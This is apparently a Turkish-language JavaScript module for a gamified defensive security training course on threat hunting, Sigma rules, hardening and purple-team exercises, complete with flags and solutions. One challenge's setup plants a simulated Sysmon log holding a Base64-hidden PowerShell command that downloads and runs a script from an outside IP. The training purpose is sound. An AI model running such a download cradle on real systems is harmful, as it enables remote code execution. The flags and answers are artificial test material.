/* SIBER//CTF v4 — BÖLÜM 17-18: Tehdit Avcılığı & Sıfır Güven / Mor Takım */
'use strict';
(function(){
RANKS.push({xp:11000,name:'Sıfır Güven Mimarı',icon:'🏛️'});
TIPS.push(
'Av, hipotezle başlar: "Kurumda Word → PowerShell zinciri var mı?" Sonra loga bak.',
'Beaconing = düzenli aralık. Ortalama değil JITTER (sapma) düşüklüğü yakalatır.',
'Sigma kuralı taşınabilir tespittir: bir kez yaz, her SIEM\'e çevir.',
'Sertleştirme sırası: kimlik → yama → segmentasyon → yedek → log. Kimlik en ucuz kazançtır.',
'Kapatamadığın açığı tespit et; tespit edemediğini yedekle. Katmanlı savunma budur.',
'Mor takım = kırmızı tekniği çalıştır, mavi kuralın gerçekten alarm verdiğini KANITLA.'
);
ACHIEVEMENTS.push(
{id:'hunt1',icon:'🔭',name:'Tehdit Avcısı',desc:'Bir Tehdit Avcılığı görevini tamamla.'},
{id:'sigma1',icon:'📐',name:'Kural Yazarı',desc:'Sigma kuralıyla zararlıyı yakala, temizi bırak.'},
{id:'zero1',icon:'🏛️',name:'Sıfır Güven',desc:'Sistem risk skorunu 20 altına indir.'},
{id:'purple1',icon:'🟣',name:'Mor Takım',desc:'6 saldırı tekniğinin tamamını tespit et.'},
{id:'v4all',icon:'🌠',name:'Akademi Fatihı',desc:'17 ve 18. bölümleri tamamen bitir.'},
{id:'ethical',icon:'⚖️',name:'Etik Sözleşme',desc:'Etik kullanım sözleşmesini onayla.'}
);
GLOSSARY.push(
['Sysmon','Windows sistem izleyicisi: süreç, ağ, dosya, DNS olaylarını zengin alanlarla loglar.'],
['EventID 1','Sysmon süreç oluşturma olayı: Image, CommandLine, ParentImage, Hashes.'],
['LOLBin','Living-off-the-land binary: powershell, certutil, mshta gibi meşru aracın kötüye kullanımı.'],
['Ebeveyn-çocuk anomalisı','WINWORD.EXE → powershell.exe gibi beklenmeyen süreç zinciri; makro zararlısı imzası.'],
['EncodedCommand','PowerShell -enc: Base64(UTF16LE) komut gizleme. Çözmek avın ilk adımıdır.'],
['Beaconing','Zararlının C2\'ye düzenli aralıkla bağlanması. Düşük jitter = otomasyon.'],
['Jitter','Aralıklardaki sapma oranı (stddev/ortalama). İnsan düzensiz, makine düzenlidir.'],
['Zeek','Ağ trafiğini conn/dns/http loglarına çeviren analiz motoru.'],
['Sigma','SIEM bağımsız tespit kuralı dili (YAML). selection + condition.'],
['Yanlış pozitif','Temiz olayın alarm üretmesi. Kural kalitesinin ana ölçütü.'],
['Sıfır Güven','"Asla güven, her zaman doğrula": kimlik + cihaz + bağlam sürekli denetlenir.'],
['Mikrosegmentasyon','Ağı küçük bölgelere ayırıp geçişleri kimlik/politika ile kısıtlama.'],
['CIS Benchmark','Sistem sertleştirme için topluluk kabul görmüş kontrol listesi.'],
['Mor Takım','Kırmızı ve mavinin birlikte çalışması: saldır → tespit et → kuralı doğrula.'],
['MITRE D3FEND','Savunma karşıtlarının bilgi tabanı; ATT&CK tekniklerine karşıt eşler.'],
['Risk Skoru','Kontrol eksiklerinin ağırlıklı toplamı; sertleştirme ilerlemesinin ölçüsü.']
);
FLASHCARDS.push(
{id:'f71',f:'Sysmon EventID 1 ne kaydeder?',b:'Süreç oluşturma: Image, CommandLine, ParentImage, kullanıcı, hash.',t:'blue'},
{id:'f72',f:'Word → PowerShell zinciri neden şüpheli?',b:'Ofis uygulaması kabuk doğurmaz; makro/zararlı belgesinin klasik imzası.',t:'blue'},
{id:'f73',f:'powershell -enc nasıl çözülür?',b:'Base64 çöz (UTF16LE). Simülasyonda: base64 -d <blob>.',t:'blue'},
{id:'f74',f:'Beaconing nasıl yakalanır?',b:'Bağlantı aralıklarının jitter\'ı düşük + tekrar sayısı yüksek → otomasyon.',t:'ag'},
{id:'f75',f:'Sigma kuralının iki ana bölümü?',b:'detection.selection (alan eşleşmesi) ve detection.condition (mantık).',t:'blue'},
{id:'f76',f:'query|endswith neden contains\'ten iyi?',b:'evil-cdn.net.legit.com gibi aldatıcı adları eler; yanlış pozitifi düşürür.',t:'blue'},
{id:'f77',f:'Sıfır Güvenin üç sürekli doğrulaması?',b:'Kimlik (MFA), cihaz sağlığı, bağlam (konum/zaman/risk).',t:'blue'},
{id:'f78',f:'En ucuz risk düşüren kontrol?',b:'MFA + en az yetki: kimlik katmanı, tek adımda büyük risk azalması.',t:'blue'},
{id:'f79',f:'Sertleştirme döngüsü?',b:'Tara → kapat → yeniden tara → doğrula → logla. Doğrulamasız kapatma sayılmaz.',t:'blue'},
{id:'f80',f:'Mor takım tatbikatının çıktısı?',b:'Kanıtlanmış tespit: teknik çalıştı, kural alarm verdi, boşluk kapatıldı.',t:'blue'}
);
INTENTS.push(
{id:'i37',label:'Sysmon süreç olaylarını listele',cmd:'sysmon -f {dosya} -e 1',desc:'Süreç oluşturma zincirini ve komut satırlarını gösterir.',flags:[['-f','log dosyası'],['-e','EventID']],params:[['dosya','/loglar/sysmon.log']]},
{id:'i38',label:'Beacon (C2) avı',cmd:'zeek -f {dosya} --beacon',desc:'Aralık/jitter analiziyle düzenli bağlantıları işaretler.',flags:[['--beacon','otomasyon analizi']],params:[['dosya','/loglar/zeek_conn.log']]},
{id:'i39',label:'Sigma kuralını test et',cmd:'sigma -r {kural} -f {log}',desc:'Kuralı örnek logda çalıştırır; zararlı/temiz ayrımını ölçer.',flags:[['-r','kural dosyası'],['-f','log dosyası']],params:[['kural','/kurallar/kural.yml'],['log','/loglar/dns.log']]},
{id:'i40',label:'Sistem risk skorunu gör',cmd:'risk',desc:'Eksik kontrolleri ve ağırlıklarını listeler.',flags:[],params:[]},
{id:'i41',label:'Sertleştirme kontrolü uygula',cmd:'harden {kontrol}',desc:'Kontrolü uygular, riski düşürür; --list ile listeyi gör.',flags:[['--list','kontroller'],['--undo','geri al']],params:[['kontrol','mfa']]},
{id:'i42',label:'Mor takım: teknik çalıştır ve tespit eşle',cmd:'atomic -t {teknik}',desc:'Saldırı simülasyonu; sonra detect -t ... -d ... ile eşle.',flags:[['-t','teknik'],['-d','tespit']],params:[['teknik','T1059']]}
);
ERRDICT.push(
{re:/Sysmon logu değil/,why:'sysmon -f ile JSON satırlı Sysmon dökümü okunur.',fix:'sysmon -f /loglar/sysmon.log -e 1'},
{re:/Zeek conn logu değil/,why:'zeek -f ile conn.log okunur.',fix:'zeek -f /loglar/zeek_conn.log --beacon'},
{re:/Sigma kuralı çözümlenemedi/,why:'detection.selection altında alan|modifier: değer satırları bekleniyor.',fix:'Panel: 📐 Sigma Editörü → hazır şablonu düzenle → Test Et.'},
{re:/bilinmeyen kontrol/,why:'harden yalnızca tanımlı kontrol kimliklerini kabul eder.',fix:'harden --list ile kimlikleri gör (mfa, patch, segment, backup, leastpriv, logging...).'},
{re:/tespit eşleşmedi/,why:'Tekniğin doğru karşıtı farklı bir tespittir.',fix:'atomic -t <teknik> çıktısındaki kanıt türünü oku; detect --list ile tespitleri gör.'}
);
CMD_DOCS.push(
['sysmon -f <log> [-e ID] [--tree]','Sysmon olaylarını okur; süreç zincirini ağaç olarak gösterir.','sysmon -f /loglar/sysmon.log -e 1 --tree'],
['zeek -f <conn.log> [--beacon]','Bağlantı özetleri; --beacon aralık/jitter analizi yapar.','zeek -f /loglar/zeek_conn.log --beacon'],
['sigma -r <kural.yml> -f <log>','Sigma alt kümesini logda test eder; zararlı/temiz ölçer.','sigma -r /kurallar/kural.yml -f /loglar/dns.log'],
['risk','Sistem risk skoru + eksik kontrol listesi.','risk'],
['harden <kontrol> | --list | --undo <k>','Sertleştirme kontrolü uygular/geri alır.','harden mfa'],
['atomic -t <T####> | --all','Mor takım saldırı simülasyonu (yerel).','atomic -t T1059'],
['detect -t <T####> -d <tespit> | --list','Tekniği tespit kuralıyla eşler; kanıt üretir.','detect -t T1059 -d sysmon1'],
['note <metin>','Görev notuna satır ekler (write-up\'a girer).','note Word→PowerShell zinciri kanıtlandı'],
['json -p <dosya>','JSON\'u girintili biçimde yazdırır.','json -p /creds.json'],
['epoch <saniye|now>','Unix zamanını okunur tarihe çevirir.','epoch 1765767600'],
['cidr <a.b.c.d/nn>','Ağ adresi, maske, kullanılabilir IP aralığı hesaplar.','cidr 10.0.0.0/24'],
['grep -A N / -B N','Eşleşme sonrası/öncesi N satır bağlam (log analizi).','grep -B 2 -A 2 enc sysmon.log']
);
Object.assign(SCT.CH_TAGS,{c17:['blue','ag'],c18:['blue','red']});

/* ================= BÖLÜM 17: TEHDİT AVCILIĞI ================= */
CHAPTERS.push({
id:'c17',no:17,title:'Tehdit Avcılığı',sub:'Sysmon, beaconing, Sigma',icon:'🔭',color:'var(--cyan)',
brief:'Alarm gelmesini bekleme — avlan. Hipotez kur, loga in, kanıtı çıkar, kuralı yaz. Av, savunmanın en proaktif halidir.',
lessons:[
{id:'c17l1',title:'Hipotez Odaklı Av & Sysmon',html:`
<h4>Av döngüsü</h4>
<p><b>Hipotez → Veri → Analiz → Kanıt → Kural.</b> "Kurumda ofis uygulaması kabuk doğuruyor mu?" iyi bir hipotezdir: ölçülebilir, logda karşılığı var, yanlışsa da öğretir.</p>
<pre class="code">sysmon -f /loglar/sysmon.log -e 1
sysmon -f /loglar/sysmon.log -e 1 --tree
sysmon -f /loglar/sysmon.log -e 3</pre>
<div class="co co-warn"><b>EBEVEYN-ÇOCUK ANOMALİSİ</b>WINWORD.EXE normalde powershell.exe doğurmaz. Bu zincir makro zararlısının imzasıdır. <code>-enc</code> ile Base64 gizlenmiş komut varsa şüphe kesinleşir.</div>
<h4>LOLBins</h4>
<p>Saldırgan kendi aracını getirmek yerine sistemdekini kullanır: powershell, certutil, mshta, rundll32. İmza tabanlı antivirüs meşru ikiliyi engellemez — bu yüzden <b>davranış</b> ve <b>komut satırı</b> analizi şart.</p>
<pre class="code">base64 -d &lt;EncodedCommand blob&gt;</pre>`},
{id:'c17l2',title:'Beaconing & Sigma Kuralları',html:`
<h4>Makine düzenlidir</h4>
<p>İnsan trafiği düzensizdir; zararlı her 60 saniyede bir C2'ye bağlanır. Aralıkların <b>jitter</b>'ı (stddev/ortalama) düşükse otomasyon şüphesi doğar.</p>
<pre class="code">zeek -f /loglar/zeek_conn.log --beacon</pre>
<h4>Sigma: taşınabilir tespit</h4>
<pre class="code">detection:
  selection:
    query|endswith: '.evil-cdn.net'
  condition: selection</pre>
<div class="co co-tip"><b>ÖZGÜLLÜK</b><code>contains</code> "evil-cdn.net.legit.com" gibi aldatıcı adları da yakalar (yanlış pozitif). <code>endswith</code> gerçek alt alan adlarını yakalar. Kural, zararlıyı yakalayıp temizi bırakmalıdır — test seti olmadan yayına alınmaz.</div>
<p>Gerçek hayatta: Sysmon + Windows Event Forwarding, Zeek/Suricata, Sigma → Splunk/Elastic çeviricisi, MITRE ATT&CK eşlemesi.</p>`}
],
quiz:[
{q:'WINWORD.EXE → powershell.exe -enc zinciri neyi düşündürür?',o:['Normal Office güncellemesi','Makro zararlısı / LOLBin istismarı','DNS hatası','Disk doluluğu'],a:1,w:'Ofis uygulaması kabuk doğurmaz; Base64 gizli komut klasik makro zararlısı imzasıdır.'},
{q:'Beaconing\'i en iyi hangi ölçü yakalar?',o:['Toplam byte','Aralıkların düşük jitter\'ı + yüksek tekrar','Port numarası','Paket boyutu'],a:1,w:'Otomasyon düzenlidir; sapma/ortalama oranı düşüktür.'},
{q:'query|endswith neden contains\'ten üstün?',o:['Daha hızlı','Aldatıcı alan adlarını eler, yanlış pozitifi azaltır','Daha kısa','Şifreler'],a:1,w:'evil-cdn.net.legit.com contains ile yakalanır ama gerçek zararlı değildir.'}
],
challenges:[
{id:'c17q1',title:'Sysmon Avı',diff:3,xp:260,flag:'SIBER{sysmon_zinciri_cozuldu}',
story:'SOC kuyruğunda alarm yok — ama hipotezin var: ofis uygulaması kabuk doğuruyor mu? Sysmon dökümünü tara, gizlenmiş komutu çöz, C2 kanıtını çıkar.',
objectives:['Süreç oluşturma olaylarını listele','Anormal ebeveyn-çocuk zincirini bul','Base64 komutu çöz ve flag\'i gönder'],
hints:['sysmon -f /loglar/sysmon.log -e 1 → tüm süreçler. ParentImage sütununa bak.','WINWORD.EXE → powershell.exe -enc <blob> zinciri anomali. --tree ile zinciri gör.','Blob\'u çöz: base64 -d <blob>. Çözülen komutta C2 adresi ve flag var.'],
solution:`<h4>Adım adım</h4><pre class="code">sysmon -f /loglar/sysmon.log -e 1
sysmon -f /loglar/sysmon.log -e 1 --tree
base64 -d &lt;EncodedCommand blob&gt;
submit SIBER{sysmon_zinciri_cozuldu}</pre>
<h4>Mantık</h4><p>Ebeveyn-çocuk ilişkisi bağlamdır: aynı powershell komutu bir yönetici oturumunda normal, Word altında zararlıdır. <code>-enc</code> Base64 gizlemedir; çözmek kanıtı açığa çıkarır. Kanıt: komut satırı + C2 adresi + zaman.</p>
<div class="co co-info"><b>SAVUNMA</b>Office makrolarını internetten gelenlerde engelle (ASR kuralları), ScriptBlock logging aç, LOLBin komut satırlarını izle.</div>`,
setup(E){
const payload='IEX (New-Object Net.WebClient).DownloadString(\'http://185.220.101.7/a.ps1\')\n# C2=185.220.101.7:8443\n# Flag: '+E.flag;
const blob=ENC.b64e(payload);
const ev=[
{id:1,t:'2026-12-16 09:02:11',proc:'explorer.exe',parent:'userinit.exe',cmd:'explorer.exe',user:'SIBER\\ajan'},
{id:1,t:'2026-12-16 09:04:02',proc:'OUTLOOK.EXE',parent:'explorer.exe',cmd:'OUTLOOK.EXE /recycle',user:'SIBER\\ajan'},
{id:1,t:'2026-12-16 09:04:38',proc:'WINWORD.EXE',parent:'OUTLOOK.EXE',cmd:'WINWORD.EXE /n "fatura_2026.docm"',user:'SIBER\\ajan'},
{id:1,t:'2026-12-16 09:04:41',proc:'powershell.exe',parent:'WINWORD.EXE',cmd:'powershell.exe -nop -w hidden -enc '+blob,user:'SIBER\\ajan',susp:true},
{id:3,t:'2026-12-16 09:04:44',proc:'powershell.exe',parent:'WINWORD.EXE',cmd:'TCP 10.0.0.2:52144 -> 185.220.101.7:8443',user:'SIBER\\ajan',susp:true},
{id:1,t:'2026-12-16 09:10:00',proc:'chrome.exe',parent:'explorer.exe',cmd:'chrome.exe --type=renderer',user:'SIBER\\ajan'},
{id:11,t:'2026-12-16 09:04:43',proc:'powershell.exe',parent:'WINWORD.EXE',cmd:'FileCreate: C:\\Users\\ajan\\AppData\\a.ps1',user:'SIBER\\ajan'}
];
E.file('/loglar/sysmon.log',ev.map(x=>JSON.stringify(x)).join('\n'));
E.file('/beni_oku.txt','AV BRIFINGI\nHipotez: ofis uygulamasi kabuk doguruyor mu?\nLog: /loglar/sysmon.log\nArac: sysmon -e 1 --tree, base64 -d');
}},
{id:'c17q2',title:'Beacon & Sigma',diff:4,xp:300,flag:'SIBER{sigma_beacon_avcisi}',
story:'Ağda bir şey düzenli nefes alıyor. Önce beacon\'ı bul, sonra DNS sorgularına özgü bir Sigma kuralı yaz: zararlıyı yakala, temizi bırak.',
objectives:['Bağlantı logunda beacon adayını bul','Sigma kuralını yaz ve test et','Kural doğrulanınca flag\'i al'],
hints:['zeek -f /loglar/zeek_conn.log --beacon → jitter düşük, tekrar yüksek olan satır C2 adayı.','📐 Sigma paneli: query|endswith: ".evil-cdn.net" — contains kullanma, aldatıcı alan adı var!','sigma -r /kurallar/kural.yml -f /loglar/dns.log → 2 zararlı, 0 yanlış pozitif → flag dosyaya yazılır.'],
solution:`<h4>Adım adım</h4><pre class="code">zeek -f /loglar/zeek_conn.log --beacon
cat /loglar/dns.log
sigma -r /kurallar/kural.yml -f /loglar/dns.log
cat /sigma_flag.txt</pre>
<h4>Mantık</h4><p>Beacon analizi istatistikseldir: 60 sn aralık, %2 jitter → otomasyon. DNS tarafında kural özgüllüğü kritiktir: <code>endswith</code> gerçek alt alan adlarını yakalar, <code>contains</code> "evil-cdn.net.legit.com" tuzağına düşer. İyi kural = yüksek yakalama + sıfır yanlış pozitif.</p>
<div class="co co-info"><b>GERÇEK HAYAT</b>Zeek conn.log + RITA/AC-Hunter beacon analizi; Sigma kuralları CI\'da test edilir, SIEM\'e çevrilir.</div>`,
setup(E){
const conn=[];
let t=1765868400;
for(let i=0;i<12;i++){ conn.push({ts:t+i*60+(i%2),src:'10.0.0.2',dst:'185.220.101.7',port:8443,bytes:412+i}); }
conn.push({ts:1765868410,src:'10.0.0.2',dst:'142.250.1.1',port:443,bytes:18422});
conn.push({ts:1765868790,src:'10.0.0.2',dst:'142.250.1.1',port:443,bytes:9120});
conn.push({ts:1765869500,src:'10.0.0.9',dst:'10.0.0.5',port:445,bytes:2200});
E.file('/loglar/zeek_conn.log',conn.map(c=>JSON.stringify(c)).join('\n'));
const dns=[
{ts:'2026-12-16 09:04:40',src:'10.0.0.2',query:'a.evil-cdn.net',mal:true},
{ts:'2026-12-16 09:05:40',src:'10.0.0.2',query:'b.evil-cdn.net',mal:true},
{ts:'2026-12-16 09:06:02',src:'10.0.0.9',query:'cdn.siber.local',mal:false},
{ts:'2026-12-16 09:07:11',src:'10.0.0.9',query:'evil-cdn.net.legit.com',mal:false},
{ts:'2026-12-16 09:08:20',src:'10.0.0.4',query:'update.microsoft.com',mal:false}
];
E.file('/loglar/dns.log',dns.map(d=>JSON.stringify(d)).join('\n'));
E.file('/kurallar/kural.yml','title: Kotu DNS\ndetection:\n  selection:\n    query|contains: "evil-cdn"\n  condition: selection');
E.set('sigma',{rule:'/kurallar/kural.yml',log:'/loglar/dns.log',samples:dns,flag:E.flag});
E.set('beacon',{file:'/loglar/zeek_conn.log',rows:conn,c2:'185.220.101.7'});
E.file('/beni_oku.txt','AV BRIFINGI\n1) zeek --beacon ile C2 adayini bul\n2) Sigma kuralini ozgünlestir (endswith!)\n3) sigma -r ... -f ... ile test et');
}}
]
});

/* ================= BÖLÜM 18: SIFIR GÜVEN & MOR TAKIM ================= */
CHAPTERS.push({
id:'c18',no:18,title:'Sıfır Güven & Mor Takım',sub:'Sertleştir, saldır, tespiti kanıtla',icon:'🏛️',color:'var(--gold)',
brief:'Son ders: kapatmayı öğren, sonra kapattığını KANITLA. Sıfır Güven bir ürün değil, sürekli doğrulama disiplinidir. Mor takım ise kırmızı ile mavinin aynı masada oturmasıdır.',
lessons:[
{id:'c18l1',title:'Sıfır Güven İlkeleri',html:`
<h4>Asla güven, her zaman doğrula</h4>
<p>Ağın içinde olmak yetki değildir. Her istekte üç şey doğrulanır: <b>kimlik</b> (MFA), <b>cihaz sağlığı</b> (yama/EDR), <b>bağlam</b> (konum, zaman, risk).</p>
<ul>
<li><b>En az yetki:</b> gereken minimum izin, gereken süre kadar.</li>
<li><b>Mikrosegmentasyon:</b> yatay hareketi fiziksel değil politika ile kes.</li>
<li><b>İhlal varsayımı:</b> "içeride biri var" varsayımıyla logla ve yedekle.</li>
</ul>
<pre class="code">risk
harden --list
harden mfa</pre>
<div class="co co-tip"><b>ÖNCELİK</b>Kimlik kontrolleri en ucuz risk düşüşünü sağlar. Yama ve segmentasyon onu izler; yedek ve loglama son kaleyi kurar.</div>`},
{id:'c18l2',title:'Sertleştirme & Mor Takım Döngüsü',html:`
<h4>Kapat → Tara → Doğrula</h4>
<p>Doğrulamasız kapatma sayılmaz. Her kontrolden sonra yeniden ölç: risk skoru düştü mü, servis hâlâ çalışıyor mu?</p>
<pre class="code">harden patch
risk
harden --undo logging   # yanlış kontrolü geri al</pre>
<div class="co co-danger"><b>TUZAK</b>Bazı "sertleştirme" hamleleri riski ARTIRIR: loglamayı kapatmak, yedeği devre dışı bırakmak. Güvenlik kullanılabilirliği yok ederse insanlar etrafından dolanır.</div>
<h4>Mor takım tatbikatı</h4>
<pre class="code">atomic -t T1059
detect --list
detect -t T1059 -d sysmon1</pre>
<p>Kırmızı tekniği çalıştırır, mavi kuralın gerçekten alarm verdiğini kanıtlarsın. Sonuç: <b>tespit boşluk haritası</b>. Gerçekte Atomic Red Team + MITRE ATT&CK Navigator + D3FEND eşlemesi kullanılır.</p>`}
],
quiz:[
{q:'Sıfır Güvenin temel varsayımı?',o:['İç ağ güvenlidir','Konum ne olursa olsun her istek doğrulanır','VPN yeterli','Yıllık denetim yeterli'],a:1,w:'Ağ konumu yetki değildir; kimlik+cihaz+bağlam sürekli doğrulanır.'},
{q:'Loglamayı kapatmak neden risk artırır?',o:['Disk dolar','Tespit ve adli kanıt kaybı — ihlal görünmez olur','CPU düşer','Hiçbir şey'],a:1,w:'Görmediğin saldırıyı durduramazsın; kanıt yoksa müdahale de yoktur.'},
{q:'Mor takım tatbikatının çıktısı nedir?',o:['Saldırı sayısı','Kanıtlanmış tespit ve boşluk haritası','Parola listesi','Port listesi'],a:1,w:'Teknik çalıştı mı, kural alarm verdi mi? Cevap tespit yatırımlarını yönlendirir.'}
],
challenges:[
{id:'c18q1',title:'Sertleştirme Sprinti',diff:3,xp:280,flag:'SIBER{risk_skoru_20_alti}',
story:'Devraldığın sistem risk skoru 100. Kontrolleri uygula, skoru 20\'nin altına indir — ama dikkat: bazı hamleler riski ARTIRIR. Ölç, uygula, doğrula.',
objectives:['Risk skorunu ve kontrol listesini gör','Doğru kontrolleri uygula','Skor ≤20 olunca flag\'i al'],
hints:['risk → mevcut skor ve eksikler. harden --list → tüm kontroller ve etkileri.','mfa, patch, segment, backup, leastpriv, logging riski düşürür. loggingoff ve backupoff TUZAK — riski artırır.','harden mfa; harden patch; harden segment; harden backup; harden leastpriv; harden logging → risk ≤20 → /sertlestirme_flag.txt'],
solution:`<h4>Adım adım</h4><pre class="code">risk
harden --list
harden mfa
harden patch
harden segment
harden leastpriv
harden backup
harden logging
risk
cat /sertlestirme_flag.txt</pre>
<h4>Mantık</h4><p>Her kontrolün ağırlığı farklıdır: kimlik (MFA) ve en az yetki en büyük düşüşü verir; segmentasyon yanal hareketi, yedek fidye etkisini, loglama tespit körünü kapatır. Loglamayı/yedeği kapatmak "sertleştirme" gibi görünür ama riski yükseltir — kullanılabilirlik ve görünürlük güvenlikten ayrılmaz.</p>
<div class="co co-info"><b>GERÇEK HAYAT</b>CIS Benchmark + Otomatik sıkılaştırma (Ansible/GPO) + sürekli tarama. Skor yerine gerçek ölçüt: kapatılan kontrol sayısı ve doğrulama kanıtı.</div>`,
setup(E){
const controls=[
{id:'mfa',name:'MFA zorunlu',desc:'Tüm uzaktan erişimde çok faktörlü doğrulama.',drop:18},
{id:'patch',name:'Yama yönetimi',desc:'Kritik yamalar 72 saat içinde.',drop:16},
{id:'segment',name:'Mikrosegmentasyon',desc:'Sunucu-istemci ve OT/IT ayrımı.',drop:15},
{id:'leastpriv',name:'En az yetki',desc:'Yerel admin kaldırıldı, LAPS uygulandı.',drop:14},
{id:'backup',name:'Çevrimdışı yedek',desc:'3-2-1 + değiştirilemez kopya.',drop:12},
{id:'logging',name:'Merkezi loglama',desc:'Sysmon + SIEM + 90 gün saklama.',drop:11},
{id:'loggingoff',name:'Loglamayı kapat',desc:'"Performans için" — tespit körlüğü yaratır.',drop:-14,bad:true},
{id:'backupoff',name:'Yedeği durdur',desc:'"Disk tasarrufu" — fidyede geri dönüş yok.',drop:-12,bad:true}
];
E.set('hard',{risk:100,controls:controls.map(c=>Object.assign({applied:false},c)),goal:20,flag:E.flag});
E.file('/beni_oku.txt','SIFIR GUVEN BRIFINGI\nrisk / harden --list\nHedef: risk <= 20\nDikkat: bazi hamleler riski ARTIRIR.');
}},
{id:'c18q2',title:'Mor Takım Tatbikatı',diff:4,xp:320,flag:'SIBER{mor_takim_tespit}',
story:'Altı teknik, altı tespit. Kırmızı tarafı simüle et, mavi kuralı eşle. Her doğru eşleşme kanıtlanmış bir tespittir. Altısı da kanıtlanınca tatbikat tamamlanır.',
objectives:['Teknikleri simüle et','Her tekniği doğru tespitle eşle','6/6 kanıtlanınca flag\'i al'],
hints:['atomic --all tüm teknikleri simüle eder; detect --list tespitleri listeler.','Kanıt türünü oku: komut satırı → sysmon1, DNS → dnsrule, kimlik → mfaalert, yanal → smbalert, fidye → backupguard, sızıntı → dlp.','detect -t T1059 -d sysmon1 ... altı doğru eşleşme → /purple_flag.txt'],
solution:`<h4>Adım adım</h4><pre class="code">atomic --all
detect --list
detect -t T1059 -d sysmon1
detect -t T1071 -d dnsrule
detect -t T1078 -d mfaalert
detect -t T1021 -d smbalert
detect -t T1486 -d backupguard
detect -t T1048 -d dlp
cat /purple_flag.txt</pre>
<h4>Mantık</h4><p>Tespit, kanıt türüne bağlanır: her teknik bir iz bırakır ve o izi okuyan kural onu yakalar. Yanlış eşleşme "kural var ama alarm yok" demektir — en tehlikeli boşluk, var sanılan tespittir.</p>
<div class="co co-info"><b>GERÇEK HAYAT</b>Atomic Red Team ile düzenli tatbikat, ATT&CK Navigator kapsama haritası, D3FEND karşıt eşlemesi. Mor takım raporu yatırımları yönlendirir.</div>`,
setup(E){
const techs=[
{id:'T1059',name:'Komut/kabuk çalıştırma',ev:'powershell -enc komut satırı',det:'sysmon1'},
{id:'T1071',name:'C2 DNS iletişimi',ev:'a.evil-cdn.net sorguları',det:'dnsrule'},
{id:'T1078',name:'Geçerli hesap kullanımı',ev:'yeni cihazdan başarılı oturum',det:'mfaalert'},
{id:'T1021',name:'Uzak servis (SMB/SSH)',ev:'iç ağda anahtarla atlama',det:'smbalert'},
{id:'T1486',name:'Fidye şifreleme',ev:'toplu dosya uzantı değişimi',det:'backupguard'},
{id:'T1048',name:'Alternatif protokolle sızdırma',ev:'dış adrese 42MB POST',det:'dlp'}
];
const dets=[
{id:'sysmon1',name:'Sysmon EID1 anomali',desc:'Ofis→kabuk zinciri ve -enc'},
{id:'dnsrule',name:'Sigma DNS kuralı',desc:'endswith zararlı alan adı'},
{id:'mfaalert',name:'Kimlik risk uyarısı',desc:'yeni cihaz/konum + MFA'},
{id:'smbalert',name:'Yanal hareket kuralı',desc:'iç ağ SMB/SSH sıçraması'},
{id:'backupguard',name:'Fidye davranış kuralı',desc:'toplu yeniden adlandırma'},
{id:'dlp',name:'Veri sızdırma kuralı',desc:'büyük dış POST'}
];
E.set('purple',{techs,dets,done:{},flag:E.flag});
E.file('/beni_oku.txt','MOR TAKIM BRIFINGI\natomic --all / detect --list\nHedef: 6/6 dogru eslesme\nPanel: 🟣 Mor Takım');
}}
]
});

/* ---- etiket / rehber / savunma ---- */
Object.assign(TAGS,{c17q1:['blue','ag','forensics'],c17q2:['blue','ag'],c18q1:['blue','red'],c18q2:['blue','red']});
Object.assign(GUIDE,{
c17q1:['Hipotez kur: hangi ebeveyn hangi çocuğu doğurmaz? Logda buna bak.','Bağlam kraldır: aynı komut Word altında zararlı, yöneticide normal.','Base64 gizleme şifreleme değildir; çöz ve kanıtı oku.'],
c17q2:['Otomasyon düzenlidir: aralık sapması düşük olan bağlantı adaydır.','Kural özgüllüğü: endswith gerçek alt alan adını yakalar, contains tuzağa düşer.','Test seti olmadan kural yayına alınmaz: zararlı yakalanmalı, temiz kalmalı.'],
c18q1:['Önce ölç (risk), sonra kapat (harden), sonra yeniden ölç.','Kimlik kontrolleri en büyük düşüşü verir; önce onları uygula.','Loglamayı/yedeği kapatmak riski ARTIRIR — görünürlük güvenlikten ayrılmaz.'],
c18q2:['Her teknik bir iz bırakır; tespit o izi okuyan kuraldır.','Kanıt türünü oku, kuralı ona göre eşle.','Var sanılan tespit en tehlikeli boşluktur — kanıtla.']
});
Object.assign(DEFENSE,{
c17q1:{q:'Ofis→kabuk zincirini kökten kesen kontrol?',o:['Antivirüs imzası','ASR kuralları + internetten gelen makroları engelle + ScriptBlock logging','Parola politikası','Ekran kilidi'],a:1,w:'Attack Surface Reduction kuralları Office\'in çocuk süreç oluşturmasını engeller; ScriptBlock logging gizlenmiş komutu görünür kılar.'},
c17q2:{q:'Beaconing\'i tespit etmenin en dayanıklı yolu?',o:['IP kara listesi','İstatistiksel aralık/jitter analizi + DNS özgün kural + egress allowlist','Port kapatmak','Banner silmek'],a:1,w:'IP değişir; davranış (düzenlilik) değişmez. Egress allowlist ise C2 kanalını kökten daraltır.'},
c18q1:{q:'Sıfır Güven uygulamasında ilk adım?',o:['Yeni güvenlik duvarı almak','Kimlik: MFA + en az yetki + koşullu erişim','Logları kapatmak','Ağı düzleştirmek'],a:1,w:'Kimlik katmanı en yüksek risk düşüşünü en düşük maliyetle verir; ağ ve cihaz kontrolleri onu izler.'},
c18q2:{q:'Tespit kapsamını sürdürülebilir ölçme?',o:['Yılda bir sızma testi','Düzenli mor takım tatbikatı + ATT&CK kapsama haritası + kural test seti','Alarm sayısını saymak','Kural sayısını artırmak'],a:1,w:'Kapsama, kanıtlanmış tespitlerle ölçülür; alarm/kural sayısı tek başına yanıltıcıdır.'}
});
})();
